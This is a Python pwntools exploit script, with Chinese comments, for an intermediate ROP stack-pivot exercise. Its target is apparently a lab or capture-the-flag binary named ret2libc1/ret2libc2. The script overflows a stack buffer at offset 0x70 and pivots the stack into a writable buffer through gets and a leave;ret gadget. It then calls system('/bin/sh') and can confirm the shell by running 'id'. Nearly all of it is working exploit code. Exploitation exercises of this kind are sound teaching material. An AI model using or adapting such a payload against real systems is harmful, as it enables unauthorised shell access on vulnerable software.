#!/usr/bin/env python3
"""中级 ROP：栈迁移—— 靶子用 ret2libc2"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = os.environ.get('TARGET', './ret2libc1')
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

elf = ELF(BIN, checksec=False)
if os.environ.get('BUF2'):
    buf2 = int(os.environ['BUF2'], 16)
elif 'buf2' in elf.symbols:
    buf2 = elf.symbols['buf2']
else:
    # 没有专门缓冲区符号时，退到 .data 之后同一可写页内的偏移
    buf2 = elf.get_section_by_name('.data').header.sh_addr + 0x100
gets        = elf.symbols['gets']
system      = elf.symbols['system']
leave       = elf.symbols['g_leave_ret']
pop_ebx_ebp = elf.symbols['g_pop_ebx_pop_ebp']
binsh       = elf.symbols.get('binsh') or elf.search(b'/bin/sh').__next__()

print('buf2=%#x binsh=%#x leave=%#x pop2=%#x' % (buf2, binsh, leave, pop_ebx_ebp))

stage1 = flat(
    b'A' * OFFSET,
    pop_ebx_ebp, 0xdeadbeef, buf2,      # ebp = buf2
    gets, leave, buf2,                  # gets(buf2) 后 return 到 leave;ret
)
stage2 = flat(
    0xdeadbeef,                         # leave 里 pop 进 ebp 的垃圾值
    system, 0xdeadbeef, binsh,
)

p = process(([RUNNER] if RUNNER else []) + [BIN])
p.recv(timeout=1.5)                     
p.sendline(stage1)
p.sendline(stage2)
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_pivot; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
